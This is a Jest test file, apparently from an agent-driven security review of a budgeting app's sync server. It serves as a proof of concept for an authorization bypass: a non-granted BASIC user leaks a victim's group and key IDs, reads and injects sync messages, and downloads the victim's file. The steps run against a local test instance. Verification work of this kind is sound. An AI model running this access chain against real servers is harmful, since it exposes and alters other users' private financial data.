// Agent179 ACTUAL-C1-VERIFY: BASIC non-grantee sync/download/info on victim file.
// Adapted from upstream src/app-sync.test.js (upload /sync helpers, jest.global-setup
// tokens: valid-token=genericAdmin ADMIN owner, valid-token-user=genericUser BASIC).
// Prints booleans/statuses/lengths/marker-presence only (no tokens/ids/group/key values).
import request from 'supertest';
import crypto from 'node:crypto';
import { handlers as app } from './app-sync.js';
import { SyncProtoBuf } from '@actual-app/crdt';

const OWNER_TOKEN = 'valid-token';
const ATTACKER_TOKEN = 'valid-token-user';
const VICTIM_CONTENT = 'VICTIM179-CONTENT-0123456789';
const VICTIM_MSG = 'VICTIMMSG-ZZMARKER179';
const ATTACKER_MSG = 'ZZMARKER179-ATTACKER';
const SINCE = '2024-01-01T00:00:00.000Z-0000-0000000000000000';
const ts = (iso, node) => `${iso}-0000-${node.padStart(16, '0')}`;

function bufferParser(res, cb) {
  const chunks = [];
  res.on('data', (c) => chunks.push(c));
  res.on('end', () => cb(null, Buffer.concat(chunks)));
  res.on('error', cb);
}

function envelope(timestamp, text) {
  const e = new SyncProtoBuf.MessageEnvelope();
  e.setTimestamp(timestamp);
  e.setIsencrypted(false);
  e.setContent(Buffer.from(text, 'utf8'));
  return e;
}

async function doSync(token, fileId, groupId, keyId, messages) {
  const req = new SyncProtoBuf.SyncRequest();
  req.setFileid(fileId);
  req.setGroupid(groupId);
  req.setKeyid(keyId);
  req.setSince(SINCE);
  req.setMessagesList(messages);
  const res = await request(app)
    .post('/sync')
    .set('x-actual-token', token)
    .set('Content-Type', 'application/actual-sync')
    .parse(bufferParser)
    .send(Buffer.from(req.serializeBinary()));
  let contents = [];
  let parseOk = false;
  if (res.statusCode === 200 && Buffer.isBuffer(res.body) && res.body.length > 0) {
    try {
      const parsed = SyncProtoBuf.SyncResponse.deserializeBinary(res.body);
      contents = parsed
        .getMessagesList()
        .map((m) => Buffer.from(m.getContent()).toString('utf8'));
      parseOk = true;
    } catch {
      parseOk = false;
    }
  }
  return {
    status: res.statusCode,
    bodyLen: Buffer.isBuffer(res.body) ? res.body.length : 0,
    count: contents.length,
    parseOk,
    hasVictim: contents.some((c) => c.includes(VICTIM_MSG)),
    hasAttacker: contents.some((c) => c.includes(ATTACKER_MSG)),
  };
}

describe('agent179 C1: BASIC non-grantee vs victim ADMIN file', () => {
  it('leaks group/key, syncs and downloads without user_access grant', async () => {
    const fileId = crypto.randomBytes(16).toString('hex');
    const keyId = 'key-id-179';
    const encryptMeta = JSON.stringify({ keyId });

    // Victim (ADMIN owner) creates file via real upload endpoint.
    const up = await request(app)
      .post('/upload-user-file')
      .set('Content-Type', 'application/encrypted-file')
      .set('x-actual-token', OWNER_TOKEN)
      .set('x-actual-name', 'victim179')
      .set('x-actual-file-id', fileId)
      .set('x-actual-format', '2')
      .set('x-actual-encrypt-meta', encryptMeta)
      .send(Buffer.from(VICTIM_CONTENT, 'utf8'));
    const groupId = up.body && up.body.groupId ? up.body.groupId : null;

    // Real client step: set encryptKeyId (upload alone leaves it null).
    const ck = await request(app)
      .post('/user-create-key')
      .set('x-actual-token', OWNER_TOKEN)
      .send({ fileId, keyId, keySalt: 'salt179', testContent: 'test179' });

    // Victim syncs one marker message into the group.
    const ownerVictimSync = groupId
      ? await doSync(OWNER_TOKEN, fileId, groupId, keyId, [
          envelope(ts('2024-02-01T00:00:00.000Z', 'A179'), VICTIM_MSG),
        ])
      : { status: 0, bodyLen: 0, count: 0, parseOk: false, hasVictim: false, hasAttacker: false };

    // Controls: list visibility (attacker BASIC has NO user_access row).
    const aList = await request(app)
      .get('/list-user-files')
      .set('x-actual-token', ATTACKER_TOKEN);
    const aListData = Array.isArray(aList.body && aList.body.data) ? aList.body.data : [];
    const oList = await request(app)
      .get('/list-user-files')
      .set('x-actual-token', OWNER_TOKEN);
    const oListData = Array.isArray(oList.body && oList.body.data) ? oList.body.data : [];

    // V1: attacker GET get-user-file-info (exact route) + POST user-get-key.
    const info = await request(app)
      .get('/get-user-file-info')
      .set('x-actual-token', ATTACKER_TOKEN)
      .set('x-actual-file-id', fileId);
    const infoData = (info.body && info.body.data) || {};
    const leakedGroupId = infoData.groupId || null;
    const leakedKeyId =
      infoData.encryptMeta && typeof infoData.encryptMeta === 'object'
        ? infoData.encryptMeta.keyId || null
        : null;
    const gk = await request(app)
      .post('/user-get-key')
      .set('x-actual-token', ATTACKER_TOKEN)
      .send({ fileId });
    const gkData = (gk.body && gk.body.data) || {};

    // V2a: attacker sync (empty) using only leaked group/key -> merged victim msgs?
    const aSyncEmpty = leakedGroupId
      ? await doSync(ATTACKER_TOKEN, fileId, leakedGroupId, leakedKeyId, [])
      : { status: 0, bodyLen: 0, count: 0, parseOk: false, hasVictim: false, hasAttacker: false };

    // V2b: attacker sync one marker message -> accepted into victim group?
    const aSyncMarker = leakedGroupId
      ? await doSync(ATTACKER_TOKEN, fileId, leakedGroupId, leakedKeyId, [
          envelope(ts('2024-03-01T00:00:00.000Z', 'B179'), ATTACKER_MSG),
        ])
      : { status: 0, bodyLen: 0, count: 0, parseOk: false, hasVictim: false, hasAttacker: false };
    const ownerAfter = groupId
      ? await doSync(OWNER_TOKEN, fileId, groupId, keyId, [])
      : { status: 0, bodyLen: 0, count: 0, parseOk: false, hasVictim: false, hasAttacker: false };

    // V3: attacker download.
    const dl = await request(app)
      .get('/download-user-file')
      .set('x-actual-token', ATTACKER_TOKEN)
      .set('x-actual-file-id', fileId)
      .parse(bufferParser);
    const dlBody = Buffer.isBuffer(dl.body) ? dl.body : Buffer.alloc(0);

    // Owner controls for same calls.
    const oInfo = await request(app)
      .get('/get-user-file-info')
      .set('x-actual-token', OWNER_TOKEN)
      .set('x-actual-file-id', fileId);
    const oDl = await request(app)
      .get('/download-user-file')
      .set('x-actual-token', OWNER_TOKEN)
      .set('x-actual-file-id', fileId)
      .parse(bufferParser);
    const oDlBody = Buffer.isBuffer(oDl.body) ? oDl.body : Buffer.alloc(0);

    const R = {
      owner_upload_status: up.statusCode,
      owner_upload_ok: up.statusCode === 200 && !!groupId,
      owner_createkey_status: ck.statusCode,
      owner_sync_victim_status: ownerVictimSync.status,
      owner_sync_victim_parseOk: ownerVictimSync.parseOk,
      attacker_list_status: aList.statusCode,
      attacker_list_contains_victim: aListData.some((r) => r.fileId === fileId),
      owner_list_status: oList.statusCode,
      owner_list_contains_victim: oListData.some((r) => r.fileId === fileId),
      v1_info_status: info.statusCode,
      v1_group_leaked: !!groupId && leakedGroupId === groupId,
      v1_key_leaked: !!leakedKeyId && leakedKeyId === keyId,
      v1_getkey_status: gk.statusCode,
      v1_getkey_key_leaked: gkData.id === keyId,
      v2_attacker_empty_status: aSyncEmpty.status,
      v2_attacker_empty_parseOk: aSyncEmpty.parseOk,
      v2_attacker_empty_count: aSyncEmpty.count,
      v2_attacker_got_victim_msg: aSyncEmpty.hasVictim,
      v2b_attacker_marker_status: aSyncMarker.status,
      v2b_attacker_marker_parseOk: aSyncMarker.parseOk,
      v2b_owner_after_status: ownerAfter.status,
      v2b_owner_after_count: ownerAfter.count,
      v2b_owner_after_contains_attacker_msg: ownerAfter.hasAttacker,
      v3_attacker_download_status: dl.statusCode,
      v3_attacker_download_len: dlBody.length,
      v3_attacker_download_contains_victim: dlBody.toString('utf8').includes(VICTIM_CONTENT),
      owner_info_status: oInfo.statusCode,
      owner_info_ok: oInfo.statusCode === 200 && !!groupId && (oInfo.body.data || {}).groupId === groupId,
      owner_download_status: oDl.statusCode,
      owner_download_len: oDlBody.length,
      owner_download_contains_victim: oDlBody.toString('utf8').includes(VICTIM_CONTENT),
    };
    console.log(`AGENT179_RESULTS ${JSON.stringify(R)}`);

    // Controls (secure expectations that should hold regardless).
    expect(R.owner_upload_ok).toBe(true);
    expect(R.attacker_list_status).toBe(200);
    expect(R.attacker_list_contains_victim).toBe(false);
    expect(R.owner_list_contains_victim).toBe(true);
    expect(R.owner_info_ok).toBe(true);
    expect(R.owner_download_status).toBe(200);
    expect(R.owner_download_len).toBeGreaterThan(0);

    // Predicted-vulnerable vectors (agent176 C1/C2/C7 chain).
    expect(R.v1_info_status).toBe(200);
    expect(R.v1_group_leaked).toBe(true);
    expect(R.v1_key_leaked).toBe(true);
    expect(R.v1_getkey_key_leaked).toBe(true);
    expect(R.v2_attacker_empty_status).toBe(200);
    expect(R.v2_attacker_got_victim_msg).toBe(true);
    expect(R.v2b_attacker_marker_status).toBe(200);
    expect(R.v2b_owner_after_contains_attacker_msg).toBe(true);
    expect(R.v3_attacker_download_status).toBe(200);
    expect(R.v3_attacker_download_len).toBeGreaterThan(0);
    expect(R.v3_attacker_download_contains_victim).toBe(true);
  }, 30000);
});
